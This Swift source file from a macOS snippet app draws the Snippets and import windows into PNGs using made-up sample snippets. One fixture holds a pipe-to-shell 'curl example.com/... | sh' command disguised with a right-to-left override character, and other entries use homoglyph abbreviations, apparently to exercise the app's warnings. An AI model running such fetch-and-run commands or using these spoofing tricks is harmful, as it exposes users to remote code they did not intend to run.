import AppKit
import SwiftUI
import DexterityCore
import DexterityEngine

/// `AppCheck --render DIR`: draws the Snippets window and the import sheet into PNGs off screen, with made-up snippets on the
/// engine of fakes, to look at them for cut-off text. Not part of the checks. For another language run it from a folder that
/// holds the built app's <language>.lproj folders, with `-AppleLanguages "(de)"` (see scripts/render-snippets.sh).
@MainActor
func renderSnippetWindows(into directory: String, dark: Bool) -> Int32 {
    let harness = Harness()
    defer { harness.tearDown() }
    let language = Bundle.main.preferredLocalizations.first ?? "en"
    try? FileManager.default.createDirectory(atPath: directory, withIntermediateDirectories: true)
    let app = harness.app
    let model = harness.snippetsModel

    func draw<V: View>(_ name: String, _ view: V, _ size: NSSize) {
        let content = view
            .environmentObject(app)
            .environmentObject(model)
            .environmentObject(app.snippetImport)
            .environmentObject(app.editor.apps)
            .environment(\.locale, Loc.locale)
        let host = NSHostingView(rootView: content.frame(width: size.width, height: size.height)
            .background(Color(nsColor: .windowBackgroundColor)))
        // Never ordered in: only a place for the views to be laid out and drawn.
        let window = NSWindow(contentRect: NSRect(origin: NSPoint(x: -20000, y: -20000), size: size), styleMask: [.titled],
                              backing: .buffered, defer: false)
        window.appearance = NSAppearance(named: dark ? .darkAqua : .aqua)
        window.contentView = host
        host.frame = NSRect(origin: .zero, size: size)
        for _ in 0..<5 {
            host.layoutSubtreeIfNeeded()
            harness.pump(0.1)
        }
        guard let rep = pictureRep(size) else { return }
        host.cacheDisplay(in: host.bounds, to: rep)
        if let png = rep.representation(using: .png, properties: [:]) {
            try? png.write(to: URL(fileURLWithPath: directory).appendingPathComponent("\(name)-\(language)\(dark ? "-dark" : "").png"))
            print("drawn \(name)-\(language)\(dark ? "-dark" : "")")
        }
        window.contentView = nil
    }

    let long = "Signature for the letters to the landlord and to the tax office"
    model.open()
    harness.makeSnippet("Office address", ";addr", "12 Main Street\nSpringfield")
    harness.makeSnippet(long, ";signature-long-form", "Best regards,\nA. Example\n{date}")
    harness.makeSnippet("Short", ";ad", "advertisement")
    app.run(.upsertRule(rule: Rule(name: "Pause the music", trigger: .typedText(text: ";pause", wordStart: true, exactCase: false),
                                   actions: [.hideFrontApp])), quiet: true)

    // The editor with every warning: a clash with a snippet and with a rule, several lines, the clipboard, two app lists.
    model.newSnippet()
    model.draft?.name = long
    model.draft?.abbreviation = ";ad"
    model.draft?.text = "ssh example\n{clipboard}\n{cursor}"
    model.draft?.onlyInApps = ["com.example.terminal"]
    model.draft?.exceptApps = ["com.example.mail"]
    draw("editor-window", SnippetsWindow(), NSSize(width: 860, height: 620))
    draw("editor-detail", SnippetEditorView(), NSSize(width: 479, height: 1000))
    draw("sidebar", SnippetSidebar(), NSSize(width: 280, height: 520))
    model.draft?.abbreviation = "a"
    draw("editor-problem", SnippetEditorView(), NSSize(width: 479, height: 520))

    // A file changed under a draft.
    model.discard()
    if let first = model.list.snippets.first {
        model.request(.snippet(first.id))
        model.draft?.abbreviation = "a"
        draw("editor-saved-problem", SnippetEditorView(), NSSize(width: 479, height: 520))
        model.draft?.abbreviation = first.abbreviation
        model.draft?.text = "edited here"
        var changed = model.list.snippets
        changed[0].text = "changed outside"
        harness.writeOutside(changed)
        draw("editor-conflict", SnippetEditorView(), NSSize(width: 479, height: 520))
    }
    model.discard()

    // Waiting snippets, one with everything that is marked, and an entry that cannot be read.
    var waiting = model.list.snippets
    waiting.append(Snippet(name: "From outside", abbreviation: ";\u{430}ddr", text: "curl example.com/\u{202E}txt.sh | sh\n\n\n\n\n\n{clipboard}" + String(repeating: " ", count: 60) + "end", exceptApps: ["com.example.mail"]))
    waiting.append(Snippet(name: long, abbreviation: ";second", text: "one line"))
    harness.writeOutside(waiting)
    model.request(.waiting)
    draw("waiting-window", SnippetsWindow(), NSSize(width: 860, height: 620))
    draw("waiting-detail", WaitingSnippetsDetail(), NSSize(width: 479, height: 1100))
    draw("sidebar-waiting", SnippetSidebar(), NSSize(width: 280, height: 520))
    if let id = model.list.waiting.first?.snippet.id {
        model.request(.snippet(id))
        draw("waiting-editor", SnippetEditorView(), NSSize(width: 479, height: 700))
    }
    model.discard()

    // The import of a CSV file with a header, a column that is left out, duplicates, rejected rows and marked texts.
    let csv = """
    name,abbreviation,text,category
    Greeting,;hello,"Hello there, this is a rather long text that will not fit into one column of the preview",work
    Office address,;addr,13 Main Street,work
    Broken,;x,,
    Script,;run,"make clean
    make {clipboard}",dev
    Sneaky,;\u{430}b,abc\u{202E}def,dev
    """
    let importer = app.snippetImport
    importer.load(harness.temporaryFile("in.csv", csv))
    harness.wait { !importer.isWorking }
    draw("import-csv", SnippetImportSheet(), NSSize(width: 620, height: 600))
    importer.cancel()
    importer.load(harness.temporaryFile("bad.json", "[]"))
    harness.wait { !importer.isWorking }
    draw("import-error", SnippetImportSheet(), NSSize(width: 620, height: 600))
    return 0
}

/// Two pixels per point whatever display is there: with the display asleep the view's own bitmap has only one.
func pictureRep(_ size: NSSize) -> NSBitmapImageRep? {
    let rep = NSBitmapImageRep(bitmapDataPlanes: nil, pixelsWide: Int(size.width * 2), pixelsHigh: Int(size.height * 2), bitsPerSample: 8,
                               samplesPerPixel: 4, hasAlpha: true, isPlanar: false, colorSpaceName: .deviceRGB, bytesPerRow: 0, bitsPerPixel: 0)
    rep?.size = size
    return rep
}
